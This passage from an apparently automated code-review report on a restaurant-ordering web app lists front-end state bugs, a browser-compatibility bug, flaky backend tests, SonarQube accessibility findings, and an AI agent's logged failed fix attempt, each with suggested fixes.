On this page, handle that error by linking to `/orders` and creating a new key for the next attempt: `const [orderKey, setOrderKey] = useState(newKey)`.

### 33. Delete dialog shows the error from a previous, different address

- **Status:** Fixed in PR #22, waiting for the quality gate
- **Type:** Bug
- **Severity:** MINOR
- **Where:** `frontend/src/app/account/page.tsx:64`
- **Found by:** Tirion
- **Finding:** `code-bug-847f58683e0b`

```tsx
     61 |   const { data, error, reload } = useApi<{ items: Address[] }>('/addresses');
     62 |   const [editing, setEditing] = useState<Address | 'new' | null>(null);
     63 |   const [deleting, setDeleting] = useState<Address | null>(null);
>    64 |   const removal = useSubmit();
     65 |   return (
     66 |     <section className="mt-10">
     67 |       <div className="flex items-center justify-between gap-4">
```

#### What's wrong

`const removal = useSubmit()` lives in the `Addresses` component, not in the delete dialog, so its state outlives the dialog. `useSubmit` only clears its `error` when `run` is called again.

If a deletion fails, the error stays in `removal.error` after the dialog is closed. Opening the dialog for another address renders `<FormError error={removal.error} />` with the old message, before anything has been tried.

`frontend/src/app/owner/menu/page.tsx` (line 14) uses the same pattern for deleting dishes and has the same problem.

#### When it happens

1. Click **Delete** on the address "Home" and confirm while offline. The dialog shows "We can't reach the server…".
2. Click **Keep address** to close it.
3. Back online, click **Delete** on "Work". The new dialog opens with the old error already showing.

#### Why it matters

Customers, and owners on the menu page, see a failure message for an action they haven't taken. They may think the deletion failed or that the service is still down. No data is affected.

#### How to fix it

Move the dialog into its own component that calls `useSubmit()`, so the state is created afresh each time it opens:

```tsx
function DeleteAddressDialog({ address, onClose, onDeleted }: Props) {
  const removal = useSubmit();
  // dialog contents, using removal.run and removal.error
}

{deleting && <DeleteAddressDialog key={deleting.id} address={deleting} onClose={() => setDeleting(null)} onDeleted={reload} />}
```

Do the same for the dish dialog on the owner menu page.

### 34. A slow "Order again" can overwrite a newer cart without asking

- **Status:** Fixed in PR #26, waiting for the quality gate
- **Type:** Bug
- **Severity:** MINOR
- **Where:** `frontend/src/components/reorder-button.tsx:29`
- **Found by:** Tirion
- **Finding:** `code-bug-8844b1244961`

```tsx
     26 |         toast('None of these dishes are available any more.');
     27 |       } else {
     28 |         const missing = order.items.length - items.length;
>    29 |         replace({ restaurant: { id: restaurant.id, name: restaurant.name, city: restaurant.city }, items }, () => {
     30 |           if (missing) toast(`${missing} of the dishes in that order ${missing === 1 ? 'is' : 'are'} no longer available.`);
     31 |           router.push('/checkout');
     32 |         });
```

#### What's wrong

`reorder()` uses the `replace` function captured when the button was clicked, then waits for the restaurant's menu to load before calling it.

`replace` in `cart.tsx` is recreated on each render and reads the `cart` value from that render. It asks for confirmation only if that `cart` is not empty. After the `await`, the captured `replace` still sees the cart as it was at the time of the click.

If the cart was empty then but has been filled since, `replace` takes the "no cart" branch. It calls `setCart(next)` without showing the "Replace your cart?" dialog. It then runs `router.push('/checkout')`, even if the user has left the orders page, because nothing cancels the pending work.

#### When it happens

With an empty cart on a slow connection, a customer clicks "Order again" on `/orders`. While the menu request is pending, they open a restaurant page and add some dishes. When the request completes, those dishes are replaced by the old order and the customer is moved to checkout. Adding dishes in a second tab during the request has the same result.

#### Why it matters

The customer loses the cart they just built, with no warning, although the cart is documented as asking before it is replaced. They could also order the wrong food if they do not notice.

#### How to fix it

Make `replace` check the current cart rather than the one captured at click time, for example through a ref in `CartProvider`:

```ts
const latest = useRef(cart);
useEffect(() => { latest.current = cart; }, [cart]);

replace(next, onDone) {
  if (latest.current) setPending({ cart: next, onDone });
  else { setCart(next); onDone(); }
}
```

Also have `ReorderButton` skip the replacement and navigation if it was unmounted while waiting.

### 35. Search, filters and paging do nothing in browsers without `URLSearchParams.size`

- **Status:** Fixed in PR #27, waiting for the quality gate
- **Type:** Bug
- **Severity:** MINOR
- **Where:** `frontend/src/components/discover.tsx:35`
- **Found by:** Tirion
- **Finding:** `code-bug-eb4d7e77cb45`

```tsx
     32 |     for (const [name, text] of Object.entries(changes)) {
     33 |       if (text) next.set(name, text);
     34 |       else next.delete(name);
>    35 |     }
     36 |     router.replace(next.size ? `/?${next}` : '/', { scroll: 'page' in changes });
     37 |   }
     38 | 
```

#### What's wrong

`update()` builds the new query string and then decides whether there is one by reading `next.size`:

```ts
router.replace(next.size ? `/?${next}` : '/', ...)
```

`URLSearchParams.prototype.size` is a recent addition: Safari 17, Chrome 113 and Firefox 112. In older browsers it is `undefined`, which is falsy, so the code always navigates to `/` and drops every parameter. The repository contains no polyfill for it.

All of the home page's filters are stored in the URL, so every control that calls `update()` is affected.

#### When it happens

A customer on Safari 16.4 to 16.6, such as an iPhone that cannot be updated past iOS 16, searches for "biryani", picks a city, taps "Pure veg" or changes the sort order. The page navigates to `/` and shows the unfiltered list. Opening a shared filtered link works until they change any filter, which clears them all.

#### Why it matters

Customers on these browsers cannot search, filter, sort or page through restaurants, and no error is shown. Other browsers are unaffected.

#### How to fix it

Use the string form, which works in every browser:

```ts
const text = next.toString();
router.replace(text ? `/?${text}` : '/', { scroll: 'page' in changes });
```

### 36. "an order leaves for delivery as soon as pickup is due" passes on some runs and fails on others

- **Status:** The fix failed: Tirion exited with code 1: ckend/package.json tool: read_slice, backend/src/services/orders.ts tool: read_slice, backend/test/orders.test.ts tool: read_slice, backend/test/helpers.ts tool: shell, Test-Path node_modules, backend/node_modules; git status --short; cd backend; node --import tsx --test test/delivery.test.ts tool: apply_patch, backend/test/delivery.test.ts tool: shell, cd backend; npm run typecheck; "typecheck exit $LASTEXITCODE"; $f=0; 1..10 \| % { node --import tsx --test test/delivery.test.ts *> $null; if ($LASTEXITCODE -ne 0) { $f++ } }; "delivery failures in 10 runs: $f"; npm test; "test exit $LASTEXITCODE"; git diff --stat tool: task_output, 9 tool: task_stop, 9 tool: shell, npm --prefix backend test tool: shell, npm --prefix backend test, failed: exit 1 tool: shell, npm --prefix backend run typecheck tool: read_slice, backend/test/pricing.test.ts tool: read_slice, backend/src/services/pricing.ts tool: shell, git status --short tirion: Waiting for the memory pass to end; ctrl+c stops waiting and closes the session tirion: incomplete after 13m 14s, 16 tool calls, 2 incomplete, 7 files, claude-opus-5-5, 379,752 input and 4,193 output tokens, $0.43, session sess_eb5e43cbe3d178db warning: stopped early because the model did not produce a usable result after retrying. Completion recovery stopped: the check still fails after one request, with no file changed since. The check `shell: npm --prefix backend test` still fails, continue it in the session with `tirion --resume sess_eb5e43cbe3d178db`
- **Type:** Flaky test
- **Severity:** not rated
- **Where:** `backend/test/delivery.test.ts`
- **Found by:** Repeated test runs
- **Finding:** `flaky-test-f4ac46483aa1`

#### What's wrong

With no code change, it passed 1 time(s) and failed 4 time(s).

#### How it failed

left 17 ms late

#### Why it matters

A test like this hides real failures, and can fail a build that has nothing wrong with it.

### 37. "a percentage coupon takes the exact share off any cart" passes on some runs and fails on others

- **Status:** Fixed in PR #17, waiting for the quality gate
- **Type:** Flaky test
- **Severity:** not rated
- **Where:** `backend/test/pricing.test.ts`
- **Found by:** Repeated test runs
- **Finding:** `flaky-test-278e7f442e4e`

#### What's wrong

With no code change, it passed 1 time(s) and failed 4 time(s).

#### How it failed

subtotal 83500

8400 !== 8350

#### Why it matters

A test like this hides real failures, and can fail a build that has nothing wrong with it.

### 38. A form label must have accessible text.

- **Status:** Fixed in PR #15, waiting for the quality gate
- **Type:** Code smell
- **Severity:** MAJOR
- **Where:** `frontend/src/app/checkout/page.tsx:170`
- **Found by:** SonarQube Cloud, rule `typescript:S6853`
- **Finding:** `cve-99a54ca7e124`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQJuEQoGrBCTx57

```tsx
    167 |                     {deliverable.length === 0 && <p className="mt-2 text-muted">Add an address in {cart.restaurant.city}. This restaurant only delivers there.</p>}
    168 |                     <div role="radiogroup" aria-label="Delivery address" className="my-3 grid gap-2">
    169 |                       {deliverable.map((item) => (
>   170 |                         <label key={item.id} className={radio}>
    171 |                           <input type="radio" name="address" className="mt-1 size-4 accent-ink" checked={item.id === address?.id} onChange={() => setChosenId(item.id)} />
    172 |                           <span className="min-w-0 break-words">
    173 |                             <strong>{item.label}</strong>
```

#### What's wrong

A form label must have accessible text.

#### The rule it breaks

Label elements should have a text label and an associated control

#### About this rule

A `<label>` element should have text content and be associated with a control.

#### How to fix it

Make sure the `<label>` has text that describes the control.

An implicit association wraps the control element inside the `<label>`. An explicit association keeps the label and control
separate, and links them with the label’s `for` attribute and the control’s `id`. Both approaches are compliant. If you lack a
control element, add one.

In JavaScript, this rule applies to JSX markup, so the examples below use JSX. In JSX, use `htmlFor` instead of `for`.

**Noncompliant code example**

```
export function FavoriteFields() {
  return (
    <>
      {/* Non-compliant: label without text */}
      <label htmlFor="favorite-sport"></label>
      <input id="favorite-sport" type="text" />

      {/* Non-compliant: missing "htmlFor" attribute on label */}
      <label>Favorite food</label>
      <input id="favorite-food" type="text" />
    </>
  );
}
```

**Compliant solution**

```
export function FavoriteFields() {
  return (
    <>
      {/* Label with text */}
      <label htmlFor="favorite-sport">Favorite sport</label>
      <input id="favorite-sport" type="text" />

      {/* Explicit association */}
      <label htmlFor="favorite-food">Favorite food</label>
      <input id="favorite-food" type="text" />

      {/* Implicit association */}
      <label>
        Favorite place
        <input id="favorite-place" type="text" />
      </label>
    </>
  );
}
```

#### Why it matters

When a label element lacks text content or an associated control, it can lead to several issues:

- Poor Accessibility: Screen readers rely on correctly associated labels to describe the function of the form control. If the
label is not properly associated with a control, it can make the form difficult or impossible for visually impaired users to understand or interact
with.
- Confusing User Interface: Labels provide users with clear instructions about what information is required in a form control.
Without a properly associated label, users might not understand what input is expected, leading to confusion and potential misuse of the form.
- Code Maintainability: Properly structured and labeled code is easier to read, understand, and maintain. When labels are not
correctly associated, it can make the code more difficult to navigate and debug, especially for new developers or those unfamiliar with the
codebase.

Control elements include:

- `<input>`
- `<meter>`
- `<output>`
- `<progress>`
- `<select>`
- `<textarea>`

**Exceptions**

Labels containing custom JSX components do not raise issues. Static analysis cannot determine whether a custom component eventually renders a
control, so SonarJS treats it as an allowed exception.

### 39. A form label must have accessible text.

- **Status:** Fixed in PR #16, waiting for the quality gate
- **Type:** Code smell
- **Severity:** MAJOR
- **Where:** `frontend/src/app/checkout/page.tsx:197`
- **Found by:** SonarQube Cloud, rule `typescript:S6853`
- **Finding:** `cve-9ebb289ada55`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQJuEQoGrBCTx58

```tsx
    194 |                     ['cod', 'Cash on delivery', 'Pay when your food arrives'],
    195 |                     ['demo', 'Demo online payment', 'Simulated: no money is taken'],
    196 |                   ].map(([id, label, detail]) => (
>   197 |                     <label key={id} className={radio}>
    198 |                       <input type="radio" name="payment" className="mt-1 size-4 accent-ink" checked={payment === id} onChange={() => setPayment(id)} />
    199 |                       <span>
    200 |                         <strong>{label}</strong>
```

#### What's wrong

A form label must have accessible text.

#### The rule it breaks

Label elements should have a text label and an associated control

#### About this rule

A `<label>` element should have text content and be associated with a control.

#### How to fix it

Make sure the `<label>` has text that describes the control.

An implicit association wraps the control element inside the `<label>`. An explicit association keeps the label and control
separate, and links them with the label’s `for` attribute and the control’s `id`. Both approaches are compliant. If you lack a
control element, add one.

In JavaScript, this rule applies to JSX markup, so the examples below use JSX. In JSX, use `htmlFor` instead of `for`.

**Noncompliant code example**

```
export function FavoriteFields() {
  return (
    <>
      {/* Non-compliant: label without text */}
      <label htmlFor="favorite-sport"></label>
      <input id="favorite-sport" type="text" />

      {/* Non-compliant: missing "htmlFor" attribute on label */}
      <label>Favorite food</label>
      <input id="favorite-food" type="text" />
    </>
  );
}
```

**Compliant solution**

```
export function FavoriteFields() {
  return (
    <>
      {/* Label with text */}
      <label htmlFor="favorite-sport">Favorite sport</label>
      <input id="favorite-sport" type="text" />

      {/* Explicit association */}
      <label htmlFor="favorite-food">Favorite food</label>
      <input id="favorite-food" type="text" />

      {/* Implicit association */}
      <label>
        Favorite place
        <input id="favorite-place" type="text" />
      </label>
    </>
  );
}
```

#### Why it matters

When a label element lacks text content or an associated control, it can lead to several issues:

- Poor Accessibility: Screen readers rely on correctly associated labels to describe the function of the form control. If the
label is not properly associated with a control, it can make the form difficult or impossible for visually impaired users to understand or interact
with.
- Confusing User Interface: Labels provide users with clear instructions about what information is required in a form control.
Without a properly associated label, users might not understand what input is expected, leading to confusion and potential misuse of the form.
- Code Maintainability: Properly structured and labeled code is easier to read, understand, and maintain. When labels are not
correctly associated, it can make the code more difficult to navigate and debug, especially for new developers or those unfamiliar with the
codebase.

Control elements include:

- `<input>`
- `<meter>`
- `<output>`
- `<progress>`
- `<select>`
- `<textarea>`

**Exceptions**

Labels containing custom JSX components do not raise issues. Static analysis cannot determine whether a custom component eventually renders a
control, so SonarJS treats it as an allowed exception.

## What was checked

- **SonarQube Cloud issues:** 19 open, of the types VULNERABILITY,BUG,CODE_SMELL. Line numbers are from Sonar's latest analysis.
- **SonarQube Cloud security hotspots:** 0 waiting for a review.
- **Tirion's review of the code:** has reviewed 60 of 60 source files. Its findings come from an AI, so confirm them before acting.
- **Flaky tests:** ran the tests 5 times and saw 2 with mixed results. One that rarely fails can be missed.
- **Port scan:** skipped, because SCAN_TARGET_HOST isn't set.
